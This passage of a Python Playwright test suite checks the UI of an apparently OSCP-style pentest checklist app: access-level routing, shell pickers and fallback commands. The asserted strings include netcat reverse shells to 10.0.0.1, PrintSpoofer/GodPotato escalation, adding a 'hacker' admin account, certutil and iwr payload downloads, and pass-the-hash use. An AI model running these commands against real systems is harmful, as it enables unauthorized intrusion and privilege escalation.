    hashrows = js("""state.loot.creds=[{user:'svc',secret:'31d6cfe0d16ae931b73c59d7e0c089c0',kind:'ntlm',machine:'BOX',active:true,scope:'domain'}];save();
      rememberCollapse('v4-ad-state',false);setAccessChoice('v4-ad-state','Not sure');renderAll();
      const c=document.querySelector('.task-card[data-id="v4-ad-state"]');
      return [...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[(b.querySelector('code.cmd-code')||{}).textContent||'',b.classList.contains('fallback-cmd')])""")
    names = [r[0][:8] for r in hashrows]
    ldap = [r for r in hashrows if r[0].startswith('nxc ldap')]
    chk('hash cred: nxc ldap --groups renders -H, is the primary, and sits above the folded net rpc',
        bool(ldap) and " -H '31d6cfe0d16ae931b73c59d7e0c089c0'" in ldap[0][0] and ldap[0][1] is False
        and 'net rpc ' in names and names.index('nxc ldap') < names.index('net rpc ') and hashrows[names.index('net rpc ')][1] is True, str(hashrows))
    js("state.loot.creds=[];save();renderAll()")
    # every visible line Kali -> no RUN ON KALI badges; mixed -> badges on the Kali lines
    js("setAccessChoice('v4-ad-state','Not sure');renderAll()")
    chk('state card, Not sure route: all lines are Kali, so no RUN ON KALI badge', js("""const c=document.querySelector('.task-card[data-id="v4-ad-state"]');
      return [...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')&&!b.closest('.access-hide')).length>0 && !c.querySelector('.cmd-block:not(.access-hide) .kali-badge')"""))
    js("setAccessChoice('v4-ad-state','');renderAll()")
    # 2026-12-12: v4-ad-state's LOOT lines are now a pointer step; the visible
    # non-step commands are all Kali-tagged (whoami/net rpc/nxc ldap/rpcclient),
    # so fixKaliBadges strips every badge ("a badge on every line says nothing").
    chk('state card, every level: visible non-step lines are all Kali, so no RUN ON KALI badge (same reason as the Not sure route)', js("""const c=document.querySelector('.task-card[data-id="v4-ad-state"]');
      return !c.querySelector('.cmd-block:not(.access-hide) .kali-badge')"""))
    chk('Post-Exploitation no longer holds a state card', not js("return data.some(i=>/Post-Exploitation/.test(i.phase)&&/state-/.test(i.id))"))
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');renderAll();
          document.querySelector('.task-card[data-id="v4-ad-state"]').classList.remove('collapsed')""")
    page.wait_for_timeout(700)
    S = '.task-card[data-id="v4-ad-state"]'
    lab = js("return document.querySelector('" + S + " .access-lab').textContent")
    chips = js("return [...document.querySelectorAll('" + S + " .access-bar:not(.shell-bar) .access-chip')].map(c=>c.textContent)")
    chk('the state card asks for your access level', lab == 'My access on this box is'
        and chips == ['show every level', 'Not sure', 'Low-priv user', 'Local admin', 'SYSTEM', 'Domain admin'], f'{lab} {chips}')
    js("[...document.querySelectorAll('" + S + " .access-chip')].find(c=>c.textContent==='Local admin').click()")
    page.wait_for_timeout(700)
    la = js("return [...document.querySelectorAll('" + S + " .cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent)")
    rl = js("return [...document.querySelectorAll('" + S + " .route-links')].filter(d=>!d.classList.contains('access-hide')).map(d=>[d.dataset.route,[...d.querySelectorAll('.rl-btn')].map(b=>b.textContent)])")
    chk('Local admin (router): no commands, one link to 3 Post-Exploitation', la == [] and rl == [['Local admin', ['3 Post-Exploitation — proof, dump, loot, spray']]], str(la) + str(rl))
    js("[...document.querySelectorAll('" + S + " .access-chip')].find(c=>c.textContent==='Domain admin').click()"); page.wait_for_timeout(600)
    rl = js("return [...document.querySelectorAll('" + S + " .route-links')].filter(d=>!d.classList.contains('access-hide')).map(d=>d.dataset.route)")
    chk('Domain admin (router): links to 9 Domain Takeover only', rl == ['Domain admin'] and not js("return [...document.querySelectorAll('" + S + " .cmd-list > .cmd-block')].some(b=>!b.classList.contains('access-hide'))"), str(rl))
    js("[...document.querySelectorAll('" + S + " .route-links:not(.access-hide) .rl-btn')][0].click()"); page.wait_for_timeout(700)
    chk('the link opens the takeover card', js("return phase") == 'AD Set: 9 Domain Takeover', js("return phase"))
    js("setPhase('Standalone: Windows Privilege Escalation');renderAll()"); page.wait_for_timeout(500)
    st = js("return data.filter(i=>/state-win|ad-state/.test(i.id)).flatMap(i=>(i.commands||[]).concat(i.alternatives||[])).filter(c=>/Admin|admin|SYSTEM/.test(c.route||'')).length")
    chk('no admin-level commands left on either state card', st == 0, str(st))
    gone = js("return data.filter(i=>/state-win|ad-state/.test(i.id)).flatMap(i=>(i.commands||[]).concat(i.alternatives||[])).map(c=>c.cmd)")
    chk('the state cards are routers: no whoami /all, flag searches, proof, GetUserSPNs or bloodhound copies',
        not any(c == 'whoami /all' or 'local.txt' in c or 'proof.txt' in c or c.startswith('impacket-GetUserSPNs') or c.startswith('bloodhound-python') for c in gone), str([c for c in gone if 'txt' in c]))
    chk('no other level leaks into Local admin',
        not any(('mk.exe' in c or 'winPEAS' in c or 'local.txt' in c or '-just-dc' in c or c == 'whoami /all') for _, c in la), str([c[:25] for _, c in la]))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute')")

    # ── per-box Access setting (real run on MS01 over evil-winrm) ───────────
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');localStorage.removeItem('oscp-atlas-shell');
          state={version:2,active:0,workspaces:[{...fresh('MS01'),target:'10.0.0.5',attacker:'10.0.0.1',domain:'corp.local',role:'member',os:'windows',
            ports:[{port:'5985',open:true}]},{...fresh('LX'),target:'10.0.0.7',os:'linux'}],loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};
          indexTaskScope();save();fields();setPhase('Standalone: Windows Privilege Escalation');setPage('checklist');renderAll();""")
    page.wait_for_timeout(800)
    chk('the header dropped Access and Role, keeping Active cred',
        not js("return !!document.getElementById('cfg-access')") and not js("return !!document.getElementById('cfg-role')")
        and js("return !!document.getElementById('cfg-cred')"))
    js("Object.keys(localStorage).filter(k=>k.startsWith('oscp-atlas-shell')).forEach(k=>localStorage.removeItem(k));setLastRoute('evil-winrm');renderAll()"); page.wait_for_timeout(700)
    chk('the route picked on a box is stored as its last route', js("return boxLastRoute()") == 'evil-winrm')
    A = '.task-card[data-id="v3-wpe-0"]'
    js("document.querySelector(arguments[0]).classList.remove('collapsed')", A)
    def aware():
        return js("""const c=document.querySelector(arguments[0]);
            return {secs:[...c.querySelectorAll('.wf-section')].map(e=>e.textContent),
              steps:[...c.querySelectorAll('.cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[(b.querySelector('.step-no')||{}).textContent,b.querySelector('code.cmd-code').textContent]),
              fold:[...c.querySelectorAll('.fallback-wrap .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[b.querySelector('code.cmd-code').textContent,(b.querySelector('.fallback-when')||{}).textContent||'']),
              all:[...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent),
              shell:(c.querySelector('.shell-bar .access-chip.on')||{}).textContent,
              callout:(c.querySelector('.cmd-callout')||{}).textContent||''}""", A)
    a = aware()
    chk('awareness is sectioned: flag, who, system, users, processes, software, network, files', a['secs'] == ['FLAG', 'WHO', 'SYSTEM', 'USERS', 'PROCESSES', 'SOFTWARE', 'NETWORK', 'FILES'], str(a['secs']))
    chk('awareness: no wmic qfe (it lives on the kernel card, with Get-HotFix)', not any(c.startswith('wmic qfe') for c in a['all'])
        and js("const k=data.find(i=>i.id==='v3-sa-42c');return (k.commands||[]).concat(k.alternatives||[]).some(c=>c.cmd.startsWith('Get-HotFix'))"))
    chk('no && chaining on the awareness card', not any('&&' in c for c in a['all']), str([c for c in a['all'] if '&&' in c]))
    chk('evil-winrm box: WinRM-safe version lines lead SYSTEM, numbered',
        [c for _, c in a['steps'][3:6]] == ['cmd /c ver', 'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName',
        'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v CurrentBuild'] and a['steps'][3][0] == '4', str(a['steps'][:7]))
    chk('and systeminfo drops into the fold marked "often denied over WinRM"',
        any(c == 'systeminfo' and 'Access denied in a WinRM session' in w for c, w in a['fold']) and 'systeminfo' not in [c for _, c in a['steps']], str(a['fold']))
    chk('the shell picker defaults to PowerShell on evil-winrm', (a['shell'] or '').startswith('PowerShell') and 'Get-LocalGroup' in a['all'] and 'net localgroup' not in a['all'], str(a['shell']))
    chk('whoami /all carries the highlighted SeImpersonate pointer by card name',
        a['callout'] == 'SeImpersonatePrivilege Enabled → Token & privilege abuse (Potatoes): GodPotato / PrintSpoofer', a['callout'])
    js("setLastRoute('RDP');renderAll()"); page.wait_for_timeout(700)
    js("document.querySelector(arguments[0]).classList.remove('collapsed')", A)
    a = aware()
    chk('RDP box: systeminfo is the primary again, version lines are its fallbacks',
        a['steps'][3][1] == 'systeminfo' and any(c == 'cmd /c ver' for c, _ in a['fold']), str(a['steps'][:5]))
    js("setLastRoute('evil-winrm');renderAll()"); page.wait_for_timeout(700)
    # low-priv card: local.txt search, no chaining, Kali lines grouped and badged
    LP = '.task-card[data-id="v4-ad-lowpriv"]'
    page.wait_for_timeout(600)  # the route switch above re-renders; wait for the low-priv card to be back before opening it
    js("setPhase('Standalone: Windows Privilege Escalation');renderAll()"); page.wait_for_timeout(400)
    js("document.querySelector(arguments[0]).classList.remove('collapsed')", LP)
    lp = js("""const c=document.querySelector(arguments[0]);
        return [...c.querySelectorAll('.cmd-list .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[b.querySelector('code.cmd-code').textContent,b.classList.contains('cmd-kali'),(b.querySelector('.kali-badge')||{}).textContent||''])""", LP)
    # 2026-12-12: v4-ad-lowpriv's loot step is now a pointer to v3-sa-41 (the
    # four-step clean sweep lives there). First visible is an empty cmd step.
    chk('low-priv card: no flag step (awareness has it), no whoami /priv - loot points to Password hunting',
        (lp[0][0]=='' or lp[0][0]=='cmdkey /list' or lp[0][0].startswith('cmd /c "cmdkey'))
        and not any('local.txt' in c or '<PATH>' in c or c == 'whoami /priv' for c, _, _ in lp), str(lp[:2]))
    st = js("return data.filter(i=>/state-win|ad-state/.test(i.id)).map(i=>[i.id,(i.commands||[]).concat(i.alternatives||[]).map(c=>c.cmd),(i.seeAlso||[]).map(s=>s.id)])")
    chk('state cards: no winPEAS / PrintSpoofer / nc download-and-run lines, links to both cards instead',
        all(not any(('winPEAS' in c or 'PrintSpoofer' in c or 'nc.exe' in c or c.endswith('quiet')) for c in cmds) and {'v3-sa-37', 'v3-sa-39'} <= set(sa) for _, cmds, sa in st), str([(i, sa) for i, _, sa in st]))
    flags = [k for _, k, _ in lp]
    # 2026-12-12: v4-ad-lowpriv's on-box loot block became a pointer step to
    # v3-sa-41, so the only non-step commands here are Kali (spray + Kerberoast
    # from Kali). Skip the on-box-vs-Kali ordering check when no on-box lines
    # exist. The spray/Kerberoast Kali lines still get the RUN ON KALI badge.
    if True in flags and False in flags:
        first = flags.index(True)
        chk('its Kali lines sit together after the on-box lines, none interleaved', first > 0 and all(flags[first:]) and not any(flags[:first]), str(flags))
    chk('each Kali line carries the RUN ON KALI badge', all(b == 'RUN ON KALI' for _, k, b in lp if k), str([b for _, k, b in lp if k][:2]))
    chk('no && chaining on the low-priv card', not any('&&' in c for c, _, _ in lp))
    # every card on these tabs whose visible lines are all Kali; the roast card is mixed now (it has a Windows line)
    kali_only = js("""const out=[];for(const ph of ['AD Set: 1 Breach','AD Set: 5 Find next host','AD Set: 6 Spray & Paths']){phase=ph;renderAll();
        for(const c of document.querySelectorAll('#checks .task-card')){const i=data.find(x=>x.id===c.dataset.id);if(!i)continue;
          const L=(i.commands||[]).concat(i.alternatives||[]).filter(x=>!x.step);
          if(L.length&&L.every(x=>x.env==='kali')&&c.querySelector('.cmd-block'))out.push([i.id,c.querySelectorAll('.kali-badge').length])}}return out""")
    chk('a Kali-only card shows no badges', bool(kali_only) and all(n == 0 for _, n in kali_only), str(kali_only))
    # route pickers default to the box's Access
    js("""phase='AD Set: 4 Pivot';renderAll();document.querySelector('.task-card[data-id="v3-pivot-0"]').classList.remove('collapsed')""")
    page.wait_for_timeout(600)
    on = js("""return [...document.querySelectorAll('.task-card[data-id="v3-pivot-0"] .access-chip.on')].map(c=>c.textContent+(c.classList.contains('from-box')?'*':''))""")
    chk('Ligolo defaults to the evil-winrm route from the box', on == ['WIN · evil-winrm*'], str(on))
    js("[...document.querySelectorAll('.task-card[data-id=\"v3-pivot-0\"] .access-chip')].find(c=>c.textContent==='all routes').click()"); page.wait_for_timeout(600)
    on = js("""return [...document.querySelectorAll('.task-card[data-id="v3-pivot-0"] .access-chip.on')].map(c=>c.textContent)""")
    chk('"all routes" still overrides the box default', on == ['all routes'], str(on))
    js("""state.active=1;save();fields();setLastRoute('SSH creds / key (from Kali)');
          phase='Standalone: Linux Post-Exploitation';renderAll();rememberCollapse('v3-sa-postlinux',false);renderAll()""")
    page.wait_for_timeout(700)
    on = js("""return [...document.querySelectorAll('.task-card[data-id="v3-sa-postlinux"] .access-chip.on')].map(c=>c.textContent)""")
    chk('the Linux root card defaults to SSH creds on a box set to SSH', on == ['SSH creds / key (from Kali)'], str(on))
    js("state.active=0;save();fields()")
    on = js("""phase='AD Set: 4 Pivot';renderAll();return [...document.querySelectorAll('.task-card[data-id="v3-pivot-0"] .access-chip.on')].map(c=>c.textContent)""")
    chk('picks are per box: MS01 keeps its own "all routes"', on == ['all routes'], str(on))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');localStorage.removeItem('oscp-atlas-shell')")

    # ── Potato card: route picker defaults from the box's Access ──────────
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');state.active=0;setLastRoute('evil-winrm');save();fields();
          setPhase('Standalone: Windows Privilege Escalation');rememberCollapse('v3-sa-39',false);renderAll()""")
    page.wait_for_timeout(700)
    PT = '.task-card[data-id="v3-sa-39"]'
    def pview():
        return js("""const c=document.querySelector(arguments[0]);
          return {on:[...c.querySelectorAll('.access-chip.on')].map(e=>e.textContent),
            steps:[...c.querySelectorAll('.cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent),
            all:[...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent),
            secs:[...c.querySelectorAll('.wf-section')].map(e=>e.textContent)}""", PT)
    v = pview()
    chk('Potato card defaults to evil-winrm from the box', v['on'] == ['evil-winrm'], str(v['on']))
    chk('evil-winrm: check spooler, Kali, iwr downloads, PrintSpoofer -c callback',
        v['secs'] == ['CHECK', 'KALI', 'DOWNLOAD', 'RUN', 'NO SHELL BACK'] and 'sc.exe query spooler' in v['steps']
        and 'sudo rlwrap nc -lvnp 443' in v['steps'] and any(c.startswith('cmd /c "powershell -c iwr ') and 'PrintSpoofer' in c and '%TEMP%\\ps.exe' in c for c in v['steps'])
        and v['steps'].index('cmd /c "%TEMP%\\ps.exe -c %TEMP%\\r.bat"') == v['steps'].index('cmd /c "echo %TEMP%\\nc.exe 10.0.0.1 443 -e cmd.exe > %TEMP%\\r.bat"') + 1, str(v['secs']) + str(v['steps']))
    # iwr is lifted over certutil on evil-winrm and reverse shells (preferOn), certutil folds under it
    chk('evil-winrm: certutil is the fallback, no -i step, no tsclient copies, no inner quotes on any on-box line',
        any(c.startswith('cmd /c "certutil ') for c in v['all']) and not any('certutil' in c for c in v['steps'])
        and not any(' -i -c ' in c or 'tsclient' in c for c in v['all'])
        and not any(c.startswith('cmd /c "') and '"' in c[8:-1] for c in v['all']), str([c[:30] for c in v['all']]))
    chk('no && chaining anywhere on the card, the whoami proof writes into %TEMP% and is read back with type',
        'cmd /c "type %TEMP%\\sys.txt"' in v['steps'] and 'cmd /c "echo whoami ^> %TEMP%\\sys.txt > %TEMP%\\w.bat"' in v['steps']
        and not any('&&' in c and 'http.server' not in c and 'net user hacker' not in c for c in v['all']))
    chk('evil-winrm: the plain PowerShell commands fold under the .bat steps (no .bat needed)',
        any(c.startswith('cd $env:TEMP; .\\ps.exe -c "$env:TEMP\\nc.exe') for c in v['all'])
        and any(c.startswith('cd $env:TEMP; .\\gp.exe -cmd "$env:TEMP\\nc.exe') for c in v['all'])
        and not any(c.startswith(('cd $env:TEMP', '%TEMP%\\')) for c in v['steps']), str([c[:40] for c in v['all']]))
    js("setAccessChoice('v3-sa-39','RDP');renderAll()"); page.wait_for_timeout(600)
    v = pview()
    chk('RDP: the plain GodPotato add-admin line folds under the a.bat steps',
        any(c.startswith('%TEMP%\\gp.exe -cmd "cmd /c net user hacker') for c in v['all']) and not any(c.startswith('cd $env:TEMP') for c in v['all']), str([c[:40] for c in v['all']]))
    chk('RDP: tsclient copies replace the downloads, ps.exe -i -c cmd is the run step, no listener',
        any('tsclient' in c for c in v['steps']) and not any('certutil' in c for c in v['steps'])
        and 'cmd /c "%TEMP%\\ps.exe -i -c cmd"' in v['steps'] and not any('nc -lvnp' in c for c in v['all']), str(v['steps']))
    chk('no bare "nc -lvnp 443" left anywhere - every 443 listener runs as root with rlwrap',
        not js("return JSON.stringify(data).match(/(^|[^ a-z])nc -lvnp 443/)"))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');setLastRoute('');save();fields()")

    # ── RDP upload pass: Remmina first, xfreerdp and HTTP as fallbacks, file check before running ──
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');state.active=0;setLastRoute('RDP');save();fields();
          setPhase('Standalone: Windows Privilege Escalation');rememberCollapse('v3-sa-37',false);rememberCollapse('v3-sa-39',false);renderAll()""")
    page.wait_for_timeout(700)
    def rv(cid):
        return js("""const c=document.querySelector('.task-card[data-id="'+arguments[0]+'"]');
          return {on:[...c.querySelectorAll('.access-chip.on')].map(e=>e.textContent),
            steps:[...c.querySelectorAll('.cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent),
            fold:[...c.querySelectorAll('.fallback-wrap .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[b.querySelector('code.cmd-code').textContent,(b.querySelector('.fallback-when')||{}).textContent||''])}""", cid)
    w = rv('v3-sa-37')
    # Foreground runs display output and keep a copy; cmd reverse shells still run in the background.
    tee = "& (Join-Path $env:TEMP 'wp.exe') 2>&1 | Tee-Object -FilePath (Join-Path $env:TEMP 'wp.txt')"
    chk('WinPEAS card on an RDP box: echo %TEMP%, Remmina, the tsclient copy, the file check, then view-and-save run',
        w['on'] == ['RDP'] and w['steps'][1] == 'cmd /c "echo %TEMP%"' and w['steps'][2] == '' and w['steps'][3] == 'cmd /c "copy \\\\tsclient\\evil\\winPEASx64.exe %TEMP%\\wp.exe"'
        and w['steps'][4] == 'cmd /c "if exist %TEMP%\\wp.exe (echo OK) else (echo MISSING)"' and w['steps'][5] == tee
        and 'cmd /c "type %TEMP%\\wp.txt"' in w['steps'], str(w['steps'][:6]))
    chk('no C:\\Windows\\Temp left on the WinPEAS card, and on-box commands match their shell routes',
        js("""const L=data.find(i=>i.id==='v3-sa-37').alternatives.filter(a=>!a.step&&!a.sample&&a.env!=='kali');
            return !L.some(a=>/Windows\\\\Temp/.test(a.cmd))&&L.every(a=>/^(cmd \\/c "|& \\(Join-Path |Start-Process -FilePath |Get-Content -Path |Get-Process wp |Stop-Process -Name wp |Remove-Item -LiteralPath |upload |download |Invoke-Binary |powershell -ep bypass -c "IEX|IEX\\(|powershell -NoProfile -Command "|tasklist \\/FI )/.test(a.cmd))"""))
    chk('no FIRST LOOK: the card opens on a pointer step to Situational awareness, then TRANSFER',
        js("""const c=document.querySelector('.task-card[data-id="v3-sa-37"]');const b=c.querySelector('.cmd-list > .cmd-block.cmd-step');
            return !!b&&b.textContent.includes('Start with Windows situational awareness.')&&!!b.querySelector('.step-links button')
              &&!/FIRST LOOK/.test(c.textContent)&&!data.find(i=>i.id==='v3-sa-37').commands.concat(data.find(i=>i.id==='v3-sa-37').alternatives).some(a=>a.cmd==='whoami /all')"""))
    chk('xfreerdp3 folds under Remmina, certutil and iwr fold under the copy with the share-name note',
        any(c.startswith('xfreerdp3') and 'Remmina is not set up' in t for c, t in w['fold'])
        and any(c.startswith('cmd /c "certutil') and "dir \\\\tsclient shows the share name if it isn't evil" in t for c, t in w['fold'])
        and not any('iwr' in c or 'upload ' in c or 'curl' in c for c, _ in w['fold'] if 'winPEAS' in c), str(w['fold'][:4]))
    chk('no HTTP-route certutil leaks into the RDP view as a primary', not any('certutil' in c for c in w['steps']))
    chk('the Remmina line is a plain step: text, no code box, badged RUN ON KALI in the card accent',
        js("""const b=[...document.querySelectorAll('.task-card[data-id="v3-sa-37"] .cmd-block.cmd-step')].find(b=>!b.classList.contains('access-hide')&&/Remmina/.test(b.textContent));
            return !!b&&getComputedStyle(b.querySelector('.cmd-row')).display==='none'&&/Connect with your Remmina profile/.test(b.textContent)
              &&b.querySelector('.kali-badge').textContent==='RUN ON KALI'
              &&(()=>{const hex=v=>v.trim().replace(/^#(..)(..)(..)$/,(m,r,g,bb)=>'rgb('+parseInt(r,16)+', '+parseInt(g,16)+', '+parseInt(bb,16)+')');const cs=getComputedStyle(b.closest('.task-card'));const bg=getComputedStyle(b.querySelector('.kali-badge')).backgroundColor;return bg===hex(cs.getPropertyValue('--cat-deep'))||bg===hex(cs.getPropertyValue('--cat'))})()"""))
    alts = js("""const c=document.querySelector('.task-card[data-id="v3-sa-37"]');
        return [...c.querySelectorAll('.cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent)""")
    # 2026-12-12 (v9): v3-sa-37 is winPEAS-only. PowerUp + Seatbelt split off
    # to its own bulked card v3-sa-37b, which carries the use + read for both.
    # v4-wpe-read is gone; winPEAS reading lives on v3-sa-37 itself.
    j37 = js("return data.find(i=>i.id==='v3-sa-37')")
    j37b = js("return data.find(i=>i.id==='v3-sa-37b')")
    chk('v3-sa-37 is winPEAS-only: no PowerUp or Seatbelt COMMANDS (sample output blocks may mention them), no OPTIONAL section',
        not any((not a.get('sample')) and ('PowerUp' in (a.get('cmd') or '') or 'Seatbelt' in (a.get('cmd') or '') or 'sb.exe' in (a.get('cmd') or '')) for a in j37['alternatives'])
        and not any('OPTIONAL' in (a.get('section') or '').upper() for a in j37['alternatives'])
        and 'winPEAS' in j37['title'] and 'PowerUp' not in j37['title'],
        str([s for s in {a.get('section') for a in j37['alternatives']} if s]))
    read_leads = [a for a in j37['alternatives'] if a.get('section') == 'READ' and a.get('step') and a.get('links')]
    chk('v3-sa-37 READ section now carries the winPEAS reading leads (link steps to the exploit cards)',
        len(read_leads) >= 5
        and any(l[0] == 'v3-sa-39' for a in read_leads for l in a['links'])
        and any(l[0] == 'v3-sa-37b' for a in read_leads for l in a['links']),
        str([a['links'][0] for a in read_leads]))
    chk('v3-sa-37b exists and carries both PowerUp and Seatbelt (bulked card)',
        j37b is not None and 'PowerUp' in j37b['title'] and 'Seatbelt' in j37b['title']
        and any('POWERUP' in (a.get('section') or '') for a in j37b['alternatives'])
        and any('SEATBELT' in (a.get('section') or '') for a in j37b['alternatives'])
        and any("IEX(New-Object" in (a.get('cmd') or '') and 'PowerUp.ps1' in a['cmd'] for a in j37b['alternatives'])
        and any('sb.exe' in (a.get('cmd') or '') for a in j37b['alternatives']),
        str({a.get('section') for a in j37b['alternatives']}))
    chk('v4-wpe-read is deleted and nothing links at it',
        not js("return data.some(i=>i.id==='v4-wpe-read'||(i.seeAlso||[]).some(s=>s.id==='v4-wpe-read'))"))
    on = js("return [...document.querySelectorAll('.task-card[data-id=\"v3-sa-37\"] .access-bar:not(.shell-bar) .access-chip')].map(c=>c.textContent)")
    chk('WinPEAS picker: cmd (rev shell) · PowerShell (evil-winrm) · RDP', on[-3:] == ['cmd (rev shell)', 'PowerShell (evil-winrm)', 'RDP'], str(on))
    js("setAccessChoice('v3-sa-37','PowerShell (evil-winrm)');renderAll()"); page.wait_for_timeout(500)
    pw = rv('v3-sa-37')
    chk('PowerShell route: only the leading call operator, no start /b; curl/iwr/upload folded, view-and-save run, download back',
        not any(__import__('re').sub(r"'[^']*'|\"[^\"]*\"|\\d?>&\\d", '', c).count('&') for c in pw['steps'] if c != tee)
        and not any('start /b' in c for c in pw['steps'] + [f for f, _ in pw['fold']])
        and any(c.startswith('cmd /c "curl http://10.0.0.1:8081/winPEASx64.exe -o %TEMP%') for c, _ in pw['fold'])
        and any(c.startswith('cmd /c "powershell -c iwr http://10.0.0.1:8081/winPEASx64.exe -OutFile %TEMP%') for c, _ in pw['fold'])
        and any(c == 'upload /home/mark/evil/winPEASx64.exe C:/Users/<USER>/AppData/Local/Temp/wp.exe' for c, _ in pw['fold'])
        and any(c == 'Invoke-Binary /home/mark/evil/winPEASx64.exe' and 'AV ate the file' in t for c, t in pw['fold'])
        and tee in pw['steps'] and "Get-Content -Path (Join-Path $env:TEMP 'wp.txt') -Tail 80" in pw['steps']
        and 'Get-Process wp -ErrorAction SilentlyContinue' in pw['steps']
        and 'Stop-Process -Name wp -Force' in pw['steps']
        and "Remove-Item -LiteralPath (Join-Path $env:TEMP 'wp.txt') -Force -ErrorAction SilentlyContinue" in pw['steps']
        and 'download C:/Users/<USER>/AppData/Local/Temp/wp.txt wp.txt' in pw['steps'], str(pw['steps']))
    js("setAccessChoice('v3-sa-37','cmd (rev shell)');renderAll()"); page.wait_for_timeout(500)
    sb = rv('v3-sa-37')
    # a rev shell cannot hold a 10-minute foreground run: Start-Process detaches it, start /b is the fallback
    chk('cmd route: detached Start-Process run, start /b folded, process controls visible, no evil-winrm upload/download/Invoke-Binary anywhere',
        any(c.startswith('powershell -NoProfile -Command "Start-Process') and "'wp.txt'" in c for c in sb['steps'])
        and any(c == 'cmd /c "start /b %TEMP%\\wp.exe > %TEMP%\\wp.txt 2>&1"' for c, _ in sb['fold'])
        and 'tasklist /FI "IMAGENAME eq wp.exe"' in sb['steps']
        and 'cmd /c "taskkill /F /IM wp.exe"' in sb['steps']
        and 'cmd /c "type %TEMP%\\wp.txt"' in sb['steps']
        and not any(c.startswith(('download ', 'upload ', 'Invoke-Binary')) for c in sb['steps'] + [f for f, _ in sb['fold']]), str(sb['steps']))
    # 2026-12-12: shell route - winPEAS chain intact; Seatbelt lives on v3-sa-37b now
    # (sample output blocks may mention Seatbelt as a pointer; those are not commands)
    chk('shell route on v3-sa-37: winPEAS chain intact, curl/iwr folded; NO Seatbelt COMMANDS anywhere on this card',
        any(c.startswith('cmd /c "certutil -urlcache -f http://10.0.0.1:8081/winPEASx64.exe ') for c in sb['steps'])
        and any(c.startswith('cmd /c "curl http://10.0.0.1:8081/winPEASx64.exe -o ') for c, _ in sb['fold'])
        and any(c.startswith('cmd /c "certutil -urlcache -f http://10.0.0.1:8081/winPEAS.bat') and 'AV' in t for c, t in sb['fold'])
        and not js("return data.find(i=>i.id==='v3-sa-37').alternatives.some(a=>!a.sample&&!a.step&&(/Seatbelt/.test(a.cmd||'')||/\\bsb\\.exe\\b/.test(a.cmd||'')))"),
        str(sb['steps']))
    chk('no dir-based file check left on any card',
        not js("return data.some(i=>(i.commands||[]).concat(i.alternatives||[]).some(a=>a.cmd.startsWith('cmd /c \\\"dir C:')))"))
    # 2026-12-12: v4-wpe-read deleted; its leads live on v3-sa-37 (winPEAS reading)
    # and v3-sa-37b (PowerUp + Seatbelt reading). Assert leads on both cards instead.
    w37 = js("""const r=data.find(i=>i.id==='v3-sa-37');return r.alternatives.filter(a=>a.step&&a.section==='READ').map(a=>a.links.map(l=>l[0]))""")
    w37b = js("""const r=data.find(i=>i.id==='v3-sa-37b');return r.alternatives.filter(a=>a.step&&a.links).map(a=>a.links.map(l=>l[0]))""")
    chk('winPEAS reading leads on v3-sa-37 route to the exploit cards',
        ['v3-sa-39'] in w37 and ['v3-wpe-1'] in w37 and ['v3-sa-41'] in w37 and ['v3-sa-37b'] in w37, str(w37))
    chk('v3-sa-37b (PowerUp + Seatbelt) carries the reading leads for both tools',
        ['v3-sa-38', 'v3-wpe-10', 'v3-sa-42'] in w37b and ['v3-sa-41'] in w37b and ['v3-sa-39'] in w37b, str(w37b))
    js("setAccessChoice('v3-sa-37','RDP');renderAll()"); page.wait_for_timeout(300)
    # a primary command cannot have its fallback on the next line (payloads follow it), so look further down the card
    lst = js("return data.flatMap(i=>{const L=(i.commands||[]).concat(i.alternatives||[]);return L.map((c,n)=>c.cmd==='sudo rlwrap nc -lvnp 443'?[i.id,L.slice(n+1).some(x=>x.cmd==='sudo nc -lvnp 443')]:null).filter(Boolean)})")
    chk('every sudo rlwrap listener has the plain sudo nc fallback after it', lst and all(ok for _, ok in lst), str([x for x in lst if not x[1]]))
    chk('the sectioned card still shows its install warning', 'Not in stock Kali' in js("return document.querySelector('.task-card[data-id=\"v3-sa-37\"] .cmd-list').textContent"))
    p = rv('v3-sa-39')
    chk('Potato card on RDP: Remmina primary, copies, a ps/gp file check before ps.exe -i',
        p['on'] == ['RDP'] and '' in p['steps'] and p['steps'].index('cmd /c "for %f in (ps.exe gp.exe) do @if exist %TEMP%\\%f (echo OK %f) else (echo MISSING %f)"') < p['steps'].index('cmd /c "%TEMP%\\ps.exe -i -c cmd"'), str(p['steps']))
    js("setAccessChoice('v3-sa-39','evil-winrm');renderAll()"); page.wait_for_timeout(500)
    p = rv('v3-sa-39')
    chk('Potato card on evil-winrm: the nc.exe check, then the r.bat line, then PrintSpoofer',
